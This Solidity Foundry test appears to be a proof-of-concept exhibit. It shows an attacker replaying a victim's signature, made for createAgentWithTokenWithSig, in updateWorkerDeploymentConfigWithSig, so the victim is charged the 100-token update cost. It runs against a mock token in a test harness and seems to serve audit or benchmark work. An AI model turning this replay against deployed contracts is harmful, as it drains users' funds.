// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant ATTACKER_PK = 0xA77AC;
    uint256 private constant COST = 100e18;

    address private victim;
    address private attacker;
    bytes32 private projectId;
    string private constant BASE64_PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();
        _fundAndApprove(victim);

        projectId = bytes32(uint256(0x123456));
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, BASE64_PROPOSAL, dummyAddress, SERVER_URL, address(mockToken), sig
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, BASE64_PROPOSAL, sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST, "victim did not lose update cost");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
